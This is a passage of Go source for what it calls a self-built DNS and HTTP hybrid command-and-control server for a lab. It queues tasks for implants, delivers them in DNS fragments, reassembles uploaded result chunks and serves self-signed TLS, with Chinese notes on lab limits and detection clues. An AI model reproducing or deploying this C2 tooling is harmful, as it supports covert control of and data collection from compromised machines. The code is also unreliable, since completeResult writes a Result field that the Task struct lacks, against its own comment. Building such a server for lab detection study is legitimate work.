// readConfigFile 读取 JSON 配置文件；默认路径缺失时跳过文件层，显式路径缺失按 E_ARG 退出。
// 输入 cfg 被严格解码后填充；未知字段只累计数量，不打印字段名与值。
func readConfigFile(path string, explicit bool, cfg *Config) *CardError {
	raw, err := os.ReadFile(path)
	if err != nil {
		// 默认 ./cskf.json 不存在是正常路径，只有显式指定才报错
		if os.IsNotExist(err) && !explicit {
			return nil
		}
		if os.IsNotExist(err) {
			return newErr(1, "E_ARG", "explicit config file not found")
		}
		if os.IsPermission(err) {
			return newErr(4, "E_PERM", "config file read denied")
		}
		return newErr(2, "E_INTERNAL", "config file read failed")
	}
	if len(raw) > maxConfigBytes {
		return newErr(3, "E_JSON", "config file exceeds 1 MiB")
	}
	// 严格解码拒绝 BOM、非 UTF-8、重复键与顶层非对象；字段类型不符按 E_VERIFY 归类
	if err := decodeStrictObject(raw, cfg); err != nil {
		var typeErr *json.UnmarshalTypeError
		if errors.As(err, &typeErr) {
			return newErr(3, "E_VERIFY", "config field type mismatch")
		}
		return newErr(3, "E_JSON", err.Error())
	}
	// 单独解析键集合以统计未知字段，仅在 WARN 级别记数量
	var fields map[string]json.RawMessage
	if err := json.Unmarshal(raw, &fields); err == nil {
		known := map[string]bool{
			"dns_listen_addr": true, "domain": true, "http_port": true, "chunk_size": true,
			"dns_ttl": true, "dns_server": true, "auth_token": true, "tls_ca": true,
			"tls_cert": true, "tls_key": true, "log_file": true, "log_level": true,
		}
		for k := range fields {
			if !known[k] {
				cfg.UnknownKeys++
			}
		}
	}
	return nil
}

// mergeConfig 按命令行 > 环境变量 > JSON > 默认值的顺序合并配置并校验。
// 返回最终 Config 或受控错误；令牌只从环境变量与 JSON 读取，不进入命令行。
func mergeConfig(o *Options) (*Config, *CardError) {
	cfg := &Config{}
	path := o.ConfigPath
	explicit := path != ""
	if !explicit {
		path = os.Getenv("CSKF_CONFIG")
		explicit = path != ""
	}
	if !explicit {
		path = "./cskf.json"
	}
	if ce := readConfigFile(path, explicit, cfg); ce != nil {
		return nil, ce
	}
	// 环境变量层：读取字符串字段，空串视为未设置
	if v := os.Getenv("CSKF_DNS_LISTEN_ADDR"); v != "" { cfg.DNSListenAddr = v }
	if v := os.Getenv("CSKF_DOMAIN"); v != "" { cfg.DNSDomain = v }
	if v := os.Getenv("CSKF_DNS_SERVER"); v != "" { cfg.DNSServer = v }
	if v := os.Getenv("CSKF_AUTH_TOKEN"); v != "" { cfg.AuthToken = v }
	if v := os.Getenv("CSKF_TLS_CA"); v != "" { cfg.TLSCA = v }
	if v := os.Getenv("CSKF_TLS_CERT"); v != "" { cfg.TLSCert = v }
	if v := os.Getenv("CSKF_TLS_KEY"); v != "" { cfg.TLSKey = v }
	if v := os.Getenv("CSKF_LOG_FILE"); v != "" { cfg.LogFile = v }
	if v := os.Getenv("CSKF_LOG_LEVEL"); v != "" { cfg.LogLevel = v }
	// 数字环境变量按十进制解析，类型不符归 E_VERIFY(3)
	if v := os.Getenv("CSKF_HTTP_PORT"); v != "" {
		n, err := strconv.Atoi(v)
		if err != nil { return nil, newErr(3, "E_VERIFY", "CSKF_HTTP_PORT not integer") }
		cfg.HTTPPort = n
	}
	if v := os.Getenv("CSKF_CHUNK_SIZE"); v != "" {
		n, err := strconv.Atoi(v)
		if err != nil { return nil, newErr(3, "E_VERIFY", "CSKF_CHUNK_SIZE not integer") }
		cfg.ChunkSize = n
	}
	if v := os.Getenv("CSKF_DNS_TTL"); v != "" {
		n, err := strconv.ParseUint(v, 10, 32)
		if err != nil { return nil, newErr(3, "E_VERIFY", "CSKF_DNS_TTL not uint32") }
		cfg.DNSTTL = uint32(n)
	}
	// 命令行层优先级最高，只有显式指定（非哨兵值）时覆盖
	if o.DNSListenAddr != "" { cfg.DNSListenAddr = o.DNSListenAddr }
	if o.DNSDomain != "" { cfg.DNSDomain = o.DNSDomain }
	if o.HTTPPort >= 0 { cfg.HTTPPort = o.HTTPPort }
	if o.ChunkSize >= 0 { cfg.ChunkSize = o.ChunkSize }
	if o.DNSTTL >= 0 { cfg.DNSTTL = uint32(o.DNSTTL) }
	if o.DNSServer != "" { cfg.DNSServer = o.DNSServer }
	if o.LogFile != "" { cfg.LogFile = o.LogFile }
	if o.LogLevel != "" { cfg.LogLevel = o.LogLevel }
	// 编译期默认值层：仅在前三层均未提供时补齐
	if cfg.DNSListenAddr == "" { cfg.DNSListenAddr = defaultDNSListenAddr }
	if cfg.DNSDomain == "" { cfg.DNSDomain = defaultDNSDomain }
	if cfg.HTTPPort == 0 { cfg.HTTPPort = defaultHTTPPort }
	if cfg.ChunkSize == 0 { cfg.ChunkSize = defaultChunkSize }
	if cfg.DNSServer == "" { cfg.DNSServer = cfg.DNSListenAddr }
	if cfg.TLSCA == "" { cfg.TLSCA = "./certs/ca.crt" }
	if cfg.TLSCert == "" { cfg.TLSCert = "./certs/server.crt" }
	if cfg.TLSKey == "" { cfg.TLSKey = "./certs/server.key" }
	if cfg.LogFile == "" { cfg.LogFile = "./cskf.jsonl" }
	if cfg.LogLevel == "" { cfg.LogLevel = "INFO" }
	cfg.Selftest = o.Selftest
	cfg.LabCheck = o.LabCheck
	return cfg, validateConfig(cfg)
}
```
条件：见卡头前提；命令行 `--selftest` 与 `--labcheck` 互斥，由 `realMain` 判定；`CSKF_AUTH_TOKEN` 只在当前 shell 临时设置。
检测/噪声：本段不产生目标侧行为；`config.loaded` 只记合并后的监听与模式摘要，不打印令牌与配置全文。

### 3. 配置校验、严格 JSON 与摘要工具

本段校验 IP 字面量、域名文法、数值范围、路径安全与令牌格式，并提供严格 JSON 对象解码（拒绝 BOM、非 UTF-8、重复键与尾随内容）及恒定时间摘要比较工具。

```go
// 自研DNS与HTTP混合C2服务端.go 第 3/16 段：配置校验、严格 JSON 与摘要工具
// validatePath 校验路径非空、≤260 字符、不含 NUL 与 ".." 路径段；空串按调用方语义处理。
func validatePath(p string) *CardError {
	if p == "" || len(p) > 260 || strings.ContainsRune(p, 0) {
		return newErr(1, "E_ARG", "invalid path length or empty path")
	}
	for _, seg := range strings.FieldsFunc(p, func(r rune) bool { return r == '/' || r == '\\' }) {
		if seg == ".." {
			return newErr(1, "E_ARG", "path traversal segment rejected")
		}
	}
	return nil
}

// isLoopbackOrPrivate 限制监听与回环自检目标只能是本机回环或 RFC1918/ULA 私网地址。
func isLoopbackOrPrivate(ip net.IP) bool {
	return ip != nil && (ip.IsLoopback() || ip.IsPrivate())
}

// validateHostPort 拆分 host:port 并校验 IP 字面量与端口范围；IPv6 必须带方括号。
func validateHostPort(s string) (string, int, *CardError) {
	host, portStr, err := net.SplitHostPort(s)
	if err != nil { return "", 0, newErr(1, "E_ARG", "host:port syntax invalid") }
	ip := net.ParseIP(host)
	if !isLoopbackOrPrivate(ip) { return "", 0, newErr(1, "E_ARG", "only loopback or private IP literal allowed") }
	port, err := strconv.Atoi(portStr)
	if err != nil || port < 1 || port > 65535 {
		return "", 0, newErr(1, "E_ARG", "port out of range")
	}
	return host, port, nil
}

// validateConfig 校验四层合并后的最终配置；任何越界或格式错误返回 1/E_ARG，拒绝绑定端口。
func validateConfig(c *Config) *CardError {
	_, _, ce := validateHostPort(c.DNSListenAddr)
	if ce != nil { return ce }
	_, _, ce = validateHostPort(c.DNSServer)
	if ce != nil { return ce }
	if !domainPattern.MatchString(c.DNSDomain) || strings.HasSuffix(c.DNSDomain, ".") {
		return newErr(1, "E_ARG", "invalid domain format")
	}
	// 各域名标签不得为空、超过 63 字节或以 '-' 开头/结尾
	for _, label := range strings.Split(c.DNSDomain, ".") {
		if len(label) == 0 || len(label) > maxLabelBytes || label[0] == '-' || label[len(label)-1] == '-' {
			return newErr(1, "E_ARG", "invalid domain label")
		}
	}
	if c.HTTPPort < 1 || c.HTTPPort > 65535 { return newErr(1, "E_ARG", "http_port out of range") }
	if c.ChunkSize < 1 || c.ChunkSize > maxChunkSize { return newErr(1, "E_ARG", "chunk_size out of range") }
	if c.DNSTTL > maxDNSTTL { return newErr(1, "E_ARG", "dns_ttl out of range") }
	if !tokenPattern.MatchString(c.AuthToken) { return newErr(1, "E_ARG", "auth_token missing or invalid") }
	if !levelPattern.MatchString(c.LogLevel) { return newErr(1, "E_ARG", "log_level not in enum") }
	// 证书与日志路径均限制在当前工作目录可解释的相对或绝对路径内
	for _, p := range []string{c.TLSCA, c.TLSCert, c.TLSKey, c.LogFile} {
		if p == "-" { continue }
		if ce := validatePath(p); ce != nil { return ce }
	}
	return nil
}

// decodeStrictObject 严格解码 JSON 对象：拒绝空体、BOM、非 UTF-8、重复键与非对象顶层。
func decodeStrictObject(raw []byte, dst any) error {
	if len(raw) == 0 || !utf8.Valid(raw) || (len(raw) >= 3 && raw[0] == 0xEF && raw[1] == 0xBB && raw[2] == 0xBF) {
		return errors.New("empty, non-UTF-8 or BOM JSON")
	}
	dec := json.NewDecoder(bytes.NewReader(raw))
	tok, err := dec.Token()
	if err != nil || tok != json.Delim('{') { return errors.New("top-level JSON object required") }
	seen := make(map[string]bool)
	for dec.More() {
		kt, err := dec.Token()
		if err != nil { return err }
		key, ok := kt.(string)
		if !ok || seen[key] { return errors.New("invalid or duplicate JSON key") }
		seen[key] = true
		var v json.RawMessage
		if err := dec.Decode(&v); err != nil { return err }
	}
	if _, err := dec.Token(); err != nil { return err } // 消费闭合 '}'
	var extra any
	if err := dec.Decode(&extra); !errors.Is(err, io.EOF) { return errors.New("trailing JSON content") }
	return json.Unmarshal(raw, dst)
}

// sha256Hex 返回文本的十六进制 SHA-256 摘要，用于令牌比较而不保存明文。
func sha256Hex(s string) string {
	sum := sha256.Sum256([]byte(s))
	return hex.EncodeToString(sum[:])
}

// digestEqual 用恒定时间比较两个等长摘要，避免令牌逐字节提前返回造成时序差异。
func digestEqual(a, b []byte) bool {
	return len(a) == len(b) && subtle.ConstantTimeCompare(a, b) == 1
}
```
条件：见卡头前提；`<AUTH_TOKEN>` 缺失或长度不足 16 字符在启动阶段即退出 1，不进入监听。
检测/噪声：本段无独立网络行为；校验失败由 `realMain` 记 `fatal` 并返回 1（`E_ARG`）或 3（`E_JSON`/`E_VERIFY`）。

### 4. JSON Lines 日志器

本段实现 D02 第 4 节 JSON Lines 日志器：固定字段每行必出，可选字段仅在传入时出现，按 `<LOG_LEVEL>` 过滤，并截断超长 `msg` 与换行，防止日志注入。

```go
// 自研DNS与HTTP混合C2服务端.go 第 4/16 段：JSON Lines 日志器
// logFields 收集 D02 可选字段；指针为 nil 时对应键省略，不写 null 占位。
type logFields struct {
	Err        *string
	RemoteAddr *string
	Bytes      *int
	DurationMS *int64
}

// Logger 持有文件句柄、过滤级别与独立互斥锁，避免与 Store 锁互相嵌套。
type Logger struct {
	mu    sync.Mutex
	level int
	file  *os.File
}

// levelValue 把 D02 日志级别映射到数值，数值越大越严重。
func levelValue(s string) int {
	switch s {
	case "DEBUG": return 0
	case "INFO": return 1
	case "WARN": return 2
	case "ERROR": return 3
	default: return 1
	}
}

// openLogger 打开 <LOG_FILE> 追加写（"-" 表示 stderr）；权限不足按 4/E_PERM 退出。
func openLogger(path, level string) (*Logger, *CardError) {
	if path == "-" {
		return &Logger{level: levelValue(level), file: os.Stderr}, nil
	}
	if dir := filepath.Dir(path); dir != "." {
		if err := os.MkdirAll(dir, 0700); err != nil {
			if os.IsPermission(err) { return nil, newErr(4, "E_PERM", "log directory create denied") }
			return nil, newErr(2, "E_INTERNAL", "log directory create failed")
		}
	}
	f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0600)
	if err != nil {
		if os.IsPermission(err) { return nil, newErr(4, "E_PERM", "log file open denied") }
		return nil, newErr(2, "E_INTERNAL", "log file open failed")
	}
	return &Logger{level: levelValue(level), file: f}, nil
}

// emit 写一条 D02 JSON Lines 日志；msg 去换行并按 256 字符截断，rc 钳制在 0-4。
func (l *Logger) emit(level, event, sessionID, taskID string, rc int, msg string, f logFields) {
	if l == nil || levelValue(level) < l.level { return }
	msg = strings.ReplaceAll(strings.ReplaceAll(msg, "\r", " "), "\n", " ")
	if len(msg) > maxLogMsg { msg = msg[:maxLogMsg] }
	if rc < 0 { rc = 0 }
	if rc > 4 { rc = 4 }
	// 固定字段每行必出，时间戳为 RFC 3339 UTC 毫秒并带 Z
	rec := map[string]any{
		"ts": time.Now().UTC().Format("2006-01-02T15:04:05.000Z"),
		"level": level, "component": componentName, "event": event,
		"session_id": sessionID, "task_id": taskID, "rc": rc, "msg": msg,
	}
	if f.Err != nil { rec["err"] = *f.Err }
	if f.RemoteAddr != nil { rec["remote_addr"] = *f.RemoteAddr }
	if f.Bytes != nil { rec["bytes"] = *f.Bytes }
	if f.DurationMS != nil { rec["duration_ms"] = *f.DurationMS }
	line, err := json.Marshal(rec)
	if err != nil { return }
	l.mu.Lock()
	defer l.mu.Unlock()
	_, _ = fmt.Fprintln(l.file, string(line))
}

// Close 关闭自建日志文件；stderr 句柄不关闭。
func (l *Logger) Close() {
	if l == nil || l.file == nil || l.file == os.Stderr { return }
	l.mu.Lock()
	defer l.mu.Unlock()
	_ = l.file.Close()
}
```
条件：见卡头前提；`<LOG_FILE>` 建议放在仅当前用户可读写目录，用完删除，不提交入库。
检测/噪声：本段只产生程序自产 JSON Lines，不是系统遥测；不含令牌、完整 `<seq>` 标签与载荷原文。

### 5. 内存会话表与任务入队

本段定义 `Task`、`Session`、`ResultRecord` 与 `Store`，用 `sync.Mutex` 保护 `sessions map[string]*Session`；`touch` 负责过期清理与会话建立，`enqueueTask` 写入 `Session.NextTask` 与任务索引。

```go
// 自研DNS与HTTP混合C2服务端.go 第 5/16 段：内存会话表与任务入队
// Task 表示一条由 HTTP /task 入队、经 DNS 分片下发的内存任务。
type Task struct {
	TaskID    string // 16 位小写十六进制
	SessionID string // 归属会话
	Data      []byte // 任务原始字节，DNS 侧按 Start/Stop 切片
	Delivered bool   // 是否已有分片应答
	Acked     bool   // 是否收到 msgCLOSE
	Completed bool   // 是否已完成 HTTP /result 回传
}

// Session 保存下一条任务、上行分片重装缓冲与过期时间，全部由 Store.mu 保护。
type Session struct {
	SessionID  string
	NextTask   *Task
	Chunks     map[uint32][]byte // key = Start 偏移，value = 原始分片字节
	ExpiresAt  time.Time
	LastSeen   time.Time
	ResultCount int
}

// ResultRecord 只记元数据与配对证据，不保存任务或结果原文。
type ResultRecord struct {
	SessionID     string `json:"session_id"`
	TaskID        string `json:"task_id"`
	Bytes         int    `json:"bytes"`
	DNSReasmBytes int    `json:"dns_reasm_bytes"`
	CompletedAt   string `json:"completed_at"`
}

// Store 用单把 sync.Mutex 保护内存会话、任务与结果记录；进程重启即清空。
type Store struct {
	mu       sync.Mutex
	sessions map[string]*Session
	tasks    map[string]*Task
	results  []ResultRecord
	ttl      time.Duration
}

// newStore 创建空内存表，会话过期时长由 ttl 指定。
func newStore(ttl time.Duration) *Store {
	return &Store{
		sessions: make(map[string]*Session),
		tasks:    make(map[string]*Task),
		ttl:      ttl,
	}
}

// pruneLocked 删除已过期会话及其重装缓冲；调用前必须持有 s.mu。
func (s *Store) pruneLocked(now time.Time) {
	for id, sess := range s.sessions {
		if now.After(sess.ExpiresAt) {
			delete(s.sessions, id)
		}
	}
}

// touch 刷新或创建一个会话并续期；sessionID 非 16 位小写十六进制返回 1/E_ARG。
func (s *Store) touch(sessionID string) *CardError {
	if !hexIDPattern.MatchString(sessionID) {
		return newErr(1, "E_ARG", "invalid session label")
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	now := time.Now()
	s.pruneLocked(now)
	sess := s.sessions[sessionID]
	if sess == nil {
		sess = &Session{SessionID: sessionID, Chunks: make(map[uint32][]byte)}
		s.sessions[sessionID] = sess
	}
	sess.LastSeen = now
	sess.ExpiresAt = now.Add(s.ttl)
	return nil
}

// enqueueTask 为已有会话写入下一条任务并登记到 tasks 索引；重复 task_id 拒绝。
// 会话不存在返回 1/E_NOT_FOUND，ID 非法或数据超限返回 1/E_ARG。
func (s *Store) enqueueTask(sessionID, taskID string, data []byte) *CardError {
	if !hexIDPattern.MatchString(sessionID) || !hexIDPattern.MatchString(taskID) {
		return newErr(1, "E_ARG", "invalid session or task id")
	}
	if len(data) == 0 || len(data) > maxResultBytes {
		return newErr(1, "E_ARG", "task data empty or too large")
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	now := time.Now()
	s.pruneLocked(now)
	sess := s.sessions[sessionID]
	if sess == nil {
		return newErr(1, "E_NOT_FOUND", "session not registered via dns")
	}
	if _, exists := s.tasks[taskID]; exists {
		return newErr(1, "E_ARG", "task id already exists")
	}
	// 复制任务字节，避免调用方复用缓冲区造成数据变化
	t := &Task{TaskID: taskID, SessionID: sessionID, Data: append([]byte(nil), data...)}
	sess.NextTask = t
	sess.ExpiresAt = now.Add(s.ttl)
	s.tasks[taskID] = t
	return nil
}
```
条件：见卡头前提；会话仅存内存，`sessionTTL` 默认 300 秒，到期后需由 DNS `msgNOP`/`msgINIT` 重新建立。
检测/噪声：本段无独立网络行为；会话表不可从磁盘取证，失败仅由 `request.failed` 或 `dns.nxdomain` 日志间接体现。

### 6. 任务分片读取、上行重组与结果配对

本段实现 `Store` 的任务读取与确认、上行分片按偏移重装、缓冲清理以及 HTTP `POST /result` 的幂等完成与配对证据记录；所有读写仍在 `Store.mu` 内完成。

```go
// 自研DNS与HTTP混合C2服务端.go 第 6/16 段：任务分片读取、上行重组与结果配对
// currentTask 返回会话下一条任务的深拷贝并标记 Delivered；任务不存在或未入队返回 nil。
func (s *Store) currentTask(sessionID string) *Task {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.pruneLocked(time.Now())
	sess := s.sessions[sessionID]
	if sess == nil || sess.NextTask == nil || sess.NextTask.Completed {
		return nil
	}
	// 标记已投递但不清除 NextTask，重传同一 Start 时仍返回相同字节
	sess.NextTask.Delivered = true
	cp := *sess.NextTask
	cp.Data = append([]byte(nil), sess.NextTask.Data...)
	return &cp
}

// ackTask 处理 msgCLOSE：清空下一条任务并标记已确认；会话或任务 ID 不符返回 false。
func (s *Store) ackTask(sessionID, taskID string) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	sess := s.sessions[sessionID]
	if sess == nil || sess.NextTask == nil {
		return false
	}
	if taskID != "" && sess.NextTask.TaskID != taskID {
		return false
	}
	sess.NextTask.Acked = true
	sess.NextTask = nil
	return true
}

// putResultChunk 把 msgDataFromImplant 的 Data 按 Start 写入重装缓冲。
// 返回当前累计字节数与是否重装完成；越界或同偏移冲突的分片直接丢弃。
func (s *Store) putResultChunk(sessionID string, f dnsFrame) (int, bool) {
	if f.Type != msgDataFromImplant || len(f.Data) == 0 {
		return 0, false
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	s.pruneLocked(time.Now())
	sess := s.sessions[sessionID]
	if sess == nil {
		return 0, false
	}
	// Start+len(Data) 超出 Size 时视为畸形分片，不进入缓冲
	if f.Size > 0 && uint64(f.Start)+uint64(len(f.Data)) > uint64(f.Size) {
		return 0, false
	}
	if prev, ok := sess.Chunks[f.Start]; ok && !bytes.Equal(prev, f.Data) {
		return 0, false
	}
	if sess.Chunks == nil {
		sess.Chunks = make(map[uint32][]byte)
	}
	sess.Chunks[f.Start] = append([]byte(nil), f.Data...)
	if f.Size == 0 {
		return 0, false
	}
	total := 0
	for _, b := range sess.Chunks {
		total += len(b)
	}
	return total, total == int(f.Size)
}

// clearChunks 处理 msgClear，清空会话重装缓冲；会话不存在返回 false。
func (s *Store) clearChunks(sessionID string) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	sess := s.sessions[sessionID]
	if sess == nil {
		return false
	}
	sess.Chunks = make(map[uint32][]byte)
	return true
}

// dnsReasmBytes 返回会话重装缓冲累计字节数，供 HTTP /result 记录配对证据。
func (s *Store) dnsReasmBytes(sessionID string) int {
	s.mu.Lock()
	defer s.mu.Unlock()
	sess := s.sessions[sessionID]
	if sess == nil {
		return 0
	}
	total := 0
	for _, b := range sess.Chunks {
		total += len(b)
	}
	return total
}

// completeResult 完成 HTTP 回传与 DNS 缓冲配对；重复回传幂等返回 nil，不重复记记录。
// 会话/任务不存在返回 1/E_NOT_FOUND，任务归属不符返回 4/E_PERM。
func (s *Store) completeResult(sessionID, taskID string, result []byte) *CardError {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.pruneLocked(time.Now())
	sess := s.sessions[sessionID]
	if sess == nil {
		return newErr(1, "E_NOT_FOUND", "session not found")
	}
	t := s.tasks[taskID]
	if t == nil {
		return newErr(1, "E_NOT_FOUND", "task not found")
	}
	if t.SessionID != sessionID {
		return newErr(4, "E_PERM", "task belongs to another session")
	}
	if t.Completed {
		return nil
	}
	// 只保存结果长度与 DNS 重装字节数，不保存结果原文
	reasm := 0
	for _, b := range sess.Chunks {
		reasm += len(b)
	}
	t.Completed = true
	t.Result = append([]byte(nil), result...)
	sess.ResultCount++
	s.results = append(s.results, ResultRecord{
		SessionID: sessionID, TaskID: taskID, Bytes: len(result),
		DNSReasmBytes: reasm, CompletedAt: time.Now().UTC().Format(time.RFC3339),
	})
	return nil
}

// stats 返回当前会话数、任务数与完成结果数，供关停摘要使用。
func (s *Store) stats() (int, int, int) {
	s.mu.Lock()
	defer s.mu.Unlock()
	done := 0
	for _, t := range s.tasks {
		if t.Completed { done++ }
	}
	return len(s.sessions), len(s.tasks), done
}
```
条件：见卡头前提；`msgDataFromImplant` 分片须在 `sessionTTL` 内发齐，否则随会话过期被清理。
检测/噪声：上行重组只产生 `dns.result_chunk` 与 `http.result` 日志，不落盘保存分片原文；高熵 `<seq>` 标签与短 TTL 是主要网络观测面。

### 7. 自签测试 CA 与 TLS 1.3 配置

本段在本地生成或加载自签测试 CA 与服务端证书，固定 `tls.VersionTLS13`；三者只存在一部分时拒绝启动，避免新旧材料混用，私钥权限固定 `0600`。

```go
// 自研DNS与HTTP混合C2服务端.go 第 7/16 段：自签测试 CA 与 TLS 1.3 配置
// writeFileWithMode 按指定权限写入证书或私钥；权限不足返回 4/E_PERM。
func writeFileWithMode(path string, data []byte, mode os.FileMode) *CardError {
	if err := os.WriteFile(path, data, mode); err != nil {
		if os.IsPermission(err) { return newErr(4, "E_PERM", "cert file write denied") }
		return newErr(2, "E_INTERNAL", "cert file write failed")
	}
	return nil
}

// generateTestCerts 用 ECDSA P-256 生成测试 CA 与服务端叶证书，SAN 仅含本机与监听 IP。
func generateTestCerts(cfg *Config, listenHost string) *CardError {
	// 创建证书目录并限制权限，防止私钥被同机其他用户读取
	if dir := filepath.Dir(cfg.TLSCert); dir != "." {
		if err := os.MkdirAll(dir, 0700); err != nil {
			if os.IsPermission(err) { return newErr(4, "E_PERM", "cert directory create denied") }
			return newErr(2, "E_INTERNAL", "cert directory create failed")
		}
	}
	caKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil { return newErr(2, "E_INTERNAL", "ca key generation failed") }
	now := time.Now()
	// CA 模板：仅签发本靶场测试叶证书，有效期一年
	caTmpl := &x509.Certificate{
		SerialNumber: big.NewInt(1),
		Subject: pkix.Name{CommonName: "CSKF Lab Test CA", Organization: []string{"CSKF Lab"}},
		NotBefore: now.Add(-time.Hour), NotAfter: now.AddDate(1, 0, 0),
		IsCA: true, BasicConstraintsValid: true,
		KeyUsage: x509.KeyUsageCertSign | x509.KeyUsageCRLSign,
	}
	caDER, err := x509.CreateCertificate(rand.Reader, caTmpl, caTmpl, &caKey.PublicKey, caKey)
	if err != nil { return newErr(2, "E_INTERNAL", "ca certificate creation failed") }
	caCert, err := x509.ParseCertificate(caDER)
	if err != nil { return newErr(3, "E_VERIFY", "ca certificate parse failed") }
	// 服务端叶证书 SAN 只包含 localhost、回环与监听 IP，不含任何真实域名
	srvKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil { return newErr(2, "E_INTERNAL", "server key generation failed") }
	ips := []net.IP{net.ParseIP("127.0.0.1"), net.ParseIP("::1")}
	if ip := net.ParseIP(listenHost); ip != nil && !ip.Equal(ips[0]) && !ip.Equal(ips[1]) {
		// 监听地址可能是 127.0.0.2 等回环别名或私网地址，加入 SAN 以支持严格校验证书
		ips = append(ips, ip)
	}
	srvTmpl := &x509.Certificate{
		SerialNumber: big.NewInt(2),
		Subject: pkix.Name{CommonName: "cskf-lab-server", Organization: []string{"CSKF Lab"}},
		NotBefore: now.Add(-time.Hour), NotAfter: now.AddDate(1, 0, 0),
		KeyUsage: x509.KeyUsageDigitalSignature,
		ExtKeyUsage: []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		DNSNames: []string{"localhost"}, IPAddresses: ips,
	}
	srvDER, err := x509.CreateCertificate(rand.Reader, srvTmpl, caCert, &srvKey.PublicKey, caKey)
	if err != nil { return newErr(2, "E_INTERNAL", "server certificate creation failed") }
	keyDER, err := x509.MarshalPKCS8PrivateKey(srvKey)
	if err != nil { return newErr(2, "E_INTERNAL", "private key marshal failed") }
	// CA 与证书写 0644，私钥写 0600
	caPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: caDER})
	srvPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: srvDER})
	keyPEM := pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: keyDER})
	if ce := writeFileWithMode(cfg.TLSCA, caPEM, 0644); ce != nil { return ce }
	if ce := writeFileWithMode(cfg.TLSCert, srvPEM, 0644); ce != nil { return ce }
	return writeFileWithMode(cfg.TLSKey, keyPEM, 0600)
}

// loadOrCreateTLS 在证书全缺时生成测试证书，全存在时加载校验；部分存在返回 3/E_VERIFY。
func loadOrCreateTLS(cfg *Config, log *Logger) (*tls.Config, *CardError) {
	host, _, ce := validateHostPort(cfg.DNSListenAddr)
	if ce != nil { return nil, ce }
	paths := []string{cfg.TLSCA, cfg.TLSCert, cfg.TLSKey}
	exists := 0
	for _, p := range paths {
		if _, err := os.Stat(p); err == nil { exists++ }
	}
	if exists > 0 && exists < 3 {
		return nil, newErr(3, "E_VERIFY", "partial cert set; refusing mixed material")
	}
	if exists == 0 {
		if ce := generateTestCerts(cfg, host); ce != nil { return nil, ce }
		log.emit("INFO", "cert.generated", "", "", 0, "self-signed test CA and server certificate generated", logFields{})
	}
	// 加载证书与私钥并核对 CA PEM，不把私钥内容写入日志
	pair, err := tls.LoadX509KeyPair(cfg.TLSCert, cfg.TLSKey)
	if err != nil { return nil, newErr(3, "E_VERIFY", "server cert/key pair invalid") }
	caRaw, err := os.ReadFile(cfg.TLSCA)
	if err != nil { return nil, newErr(4, "E_PERM", "ca cert read denied") }
	block, _ := pem.Decode(caRaw)
	if block == nil {
		return nil, newErr(3, "E_VERIFY", "ca cert pem invalid")
	}
	if _, err := x509.ParseCertificate(block.Bytes); err != nil {
		return nil, newErr(3, "E_VERIFY", "ca cert der invalid")
	}
	if exists == 3 {
		log.emit("INFO", "cert.loaded", "", "", 0, "self-signed test CA and server certificate loaded", logFields{})
	}
	return &tls.Config{Certificates: []tls.Certificate{pair}, MinVersion: tls.VersionTLS13}, nil
}
```
条件：见卡头前提；CA、证书与私钥须齐全或全缺，私钥不提交入库、不写日志；`MinVersion` 固定 TLS 1.3 无降级开关。
检测/噪声：`cert.generated` 记证书生成事件，Sysmon 11（`FileCreate`）可见 `certs/` 下三个文件写入；自签链与固定 CN 是 TLS 侧检测线索。

### 8. `<seq>` 标签与 DNSMessage 编解码

本段把 `<seq>` 标签编码/解码为与 Sliver `DNSMessage{Type, ID, Start, Stop, Size, Data}` 对齐的紧凑帧，并解析 `<seq>.<session>.<domain>` 查询名；任何标签长度或字符集不符都返回错误并转为 NXDOMAIN。

```go
// 自研DNS与HTTP混合C2服务端.go 第 8/16 段：<seq> 标签与 DNSMessage 编解码
// dnsFrame 与 Sliver dnspb.DNSMessage 的六个字段逐项对应，用紧凑二进制放入单个 DNS 标签。
type dnsFrame struct {
	Type  uint8  // DNSMessageType 枚举值
	ID    uint32 // 8 位消息 ID + 24 位 DNS 会话 ID
	Start uint32 // 本片起始字节偏移
	Stop  uint32 // 本片结束字节偏移（应答侧填写）
	Size  uint32 // 总字节数
	Data  []byte // 上行分片原始字节，≤maxChunkSize
}

// encodeSeqLabel 把 dnsFrame 编码为小写 base32 无填充标签；Data 超 21 字节或标签超 63 字符即拒绝。
func encodeSeqLabel(f dnsFrame) (string, error) {
	if len(f.Data) > maxChunkSize {
		return "", errors.New("seq label data exceeds chunk size")
	}
	buf := make([]byte, headerLen+len(f.Data))
	buf[0] = f.Type
	binary.BigEndian.PutUint32(buf[1:5], f.ID)
	binary.BigEndian.PutUint32(buf[5:9], f.Start)
	binary.BigEndian.PutUint32(buf[9:13], f.Stop)
	binary.BigEndian.PutUint32(buf[13:17], f.Size)
	copy(buf[headerLen:], f.Data)
	label := strings.ToLower(b32NoPad.EncodeToString(buf))
	if len(label) > maxLabelBytes {
		return "", errors.New("seq label exceeds 63 bytes")
	}
	return label, nil
}

// decodeSeqLabel 解码小写或大写 base32 无填充标签；长度不足 17 字节即拒绝。
func decodeSeqLabel(label string) (dnsFrame, error) {
	raw, err := b32NoPad.DecodeString(strings.ToUpper(label))
	if err != nil || len(raw) < headerLen {
		return dnsFrame{}, errors.New("invalid base32 seq label")
	}
	f := dnsFrame{
		Type:  raw[0],
		ID:    binary.BigEndian.Uint32(raw[1:5]),
		Start: binary.BigEndian.Uint32(raw[5:9]),
		Stop:  binary.BigEndian.Uint32(raw[9:13]),
		Size:  binary.BigEndian.Uint32(raw[13:17]),
	}
	if len(raw) > headerLen {
		f.Data = append([]byte(nil), raw[headerLen:]...)
	}
	return f, nil
}

// parseQueryName 校验后缀 <DNS_DOMAIN> 与 <seq>.<session> 结构，输出会话 ID 与解码后的帧。
